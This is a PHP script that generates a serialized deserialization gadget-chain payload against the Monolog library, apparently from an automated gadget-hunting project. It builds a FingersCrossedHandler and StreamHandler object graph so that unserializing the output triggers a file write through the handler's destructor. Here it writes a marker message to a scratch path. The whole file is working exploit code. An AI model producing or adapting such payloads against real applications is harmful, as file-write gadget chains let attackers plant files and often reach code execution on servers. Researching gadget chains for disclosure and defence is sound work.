<?php
/**
 * PHP deserialization-chain payload generator
 * project: monolog  chain: fw-1
 * chain: Handler::__destruct` on `FingersCrossedHandler → close` :149 → `flushBuffer` :176 → `StreamHandler::handleBatch` (Handler.php:27) → `AbstractProcessingHandler::handle` :32 → `StreamHandler::write` :128 → `createDir` :264 / `fopen($url,$fileOpenMode)` :158 → `streamWrite` :218 → `fwrite` :224 → fopen
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fw-1.php > payload.ser
 */

namespace Monolog\Handler {
#[\AllowDynamicProperties]
class FingersCrossedHandler {
    public $handler;
    public $activationStrategy;
    public $buffering;
    public $bufferSize;
    public $buffer;
    public $stopBuffering;
    public $passthruLevel;
    public $bubble;
    public $processors;
}

#[\AllowDynamicProperties]
class StreamHandler {
    public $streamChunkSize;
    public $stream;
    public $url;
    public $errorMessage;
    public $filePermission;
    public $useLocking;
    public $fileOpenMode;
    public $dirCreated;
    public $retrying;
    public $inodeUrl;
    public $level;
    public $bubble;
    public $processors;
    public $formatter;
}
}

namespace Monolog\Handler\FingersCrossed {
#[\AllowDynamicProperties]
class ErrorLevelActivationStrategy {
    public $actionLevel;
}
}

namespace Monolog {
#[\AllowDynamicProperties]
class LogRecord {
    public $datetime;
    public $channel;
    public $level;
    public $message;
    public $context;
    public $extra;
    public $formatted;
}

enum Level {
    // enum stub (real enum wins once loaded via bootstrap)
    case Debug; case Warning; case Emergency;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
$BOOT = \getenv('HUNT_BOOT') ?: "/data/phpggc-hunt/projects/monolog/vendor/autoload.php";
// register PSR-4/classmap only (composer files not executed, avoiding framework eager classes conflicting with stubs)
$V = dirname($BOOT);
require $V . '/composer/ClassLoader.php';
$__l = new \Composer\Autoload\ClassLoader();
$__p4 = require $V . '/composer/autoload_psr4.php';
foreach ($__p4 as $__ns => $__paths) $__l->addPsr4($__ns, $__paths);
if (is_file($V . '/composer/autoload_classmap.php')) $__l->addClassMap(require $V . '/composer/autoload_classmap.php');
$__l->register();
\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        $n += 3; // DateTime/DateTimeImmutable fragment always has 3 property values (date/timezone_type/timezone)
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if ($cn !== 'DateTimeZone' && method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Monolog\\Handler\\FingersCrossedHandler'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00handler", "\x00*\x00activationStrategy", "\x00*\x00buffering", "\x00*\x00bufferSize", "\x00*\x00buffer", "\x00*\x00stopBuffering", "\x00*\x00passthruLevel", "\x00*\x00bubble", "\x00*\x00processors"];
$v2 = (new \ReflectionClass('Monolog\\Handler\\StreamHandler'))->newInstanceWithoutConstructor();
$v2->__props = ["\x00*\x00streamChunkSize", "\x00*\x00stream", "\x00*\x00url", "\x00Monolog\\Handler\\StreamHandler\x00errorMessage", "\x00*\x00filePermission", "\x00*\x00useLocking", "\x00*\x00fileOpenMode", "\x00Monolog\\Handler\\StreamHandler\x00dirCreated", "\x00Monolog\\Handler\\StreamHandler\x00retrying", "\x00Monolog\\Handler\\StreamHandler\x00inodeUrl", "\x00*\x00level", "\x00*\x00bubble", "\x00*\x00processors", "\x00*\x00formatter"];
setp($v2, "streamChunkSize", 10485760);
setp($v2, "stream", null);
setp($v2, "url", "/data/phpggc-hunt/projects/monolog/exh/scratch/fw-1/fw-1.out");
setp($v2, "errorMessage", null);
setp($v2, "filePermission", null);
setp($v2, "useLocking", false);
setp($v2, "fileOpenMode", "a");
setp($v2, "dirCreated", null);
setp($v2, "retrying", false);
setp($v2, "inodeUrl", null);
setp($v2, "level", enum_of(\Monolog\Level::Debug));
setp($v2, "bubble", true);
setp($v2, "processors", []);
setp($v2, "formatter", null);
setp($v1, "handler", $v2);
$v17 = (new \ReflectionClass('Monolog\\Handler\\FingersCrossed\\ErrorLevelActivationStrategy'))->newInstanceWithoutConstructor();
$v17->__props = ["\x00Monolog\\Handler\\FingersCrossed\\ErrorLevelActivationStrategy\x00actionLevel"];
setp($v17, "actionLevel", enum_of(\Monolog\Level::Warning));
setp($v1, "activationStrategy", $v17);
setp($v1, "buffering", true);
setp($v1, "bufferSize", 0);
$v22 = (new \ReflectionClass('Monolog\\LogRecord'))->newInstanceWithoutConstructor();
$v22->__props = ["datetime", "channel", "level", "message", "context", "extra", "formatted"];
$v23 = new DT("O:17:\"DateTimeImmutable\":3:{s:4:\"date\";s:26:\"2026-01-02 03:04:05.000000\";s:13:\"timezone_type\";i:3;s:8:\"timezone\";s:3:\"UTC\";}");
setp($v22, "datetime", $v23);
setp($v22, "channel", "hunt");
setp($v22, "level", enum_of(\Monolog\Level::Emergency));
setp($v22, "message", "HUNT_FW_monolog_exh_f1");
setp($v22, "context", []);
setp($v22, "extra", []);
setp($v22, "formatted", null);
setp($v1, "buffer", [0 => $v22]);
setp($v1, "stopBuffering", true);
setp($v1, "passthruLevel", enum_of(\Monolog\Level::Debug));
setp($v1, "bubble", true);
setp($v1, "processors", []);

echo hunt_ws($v1);
}
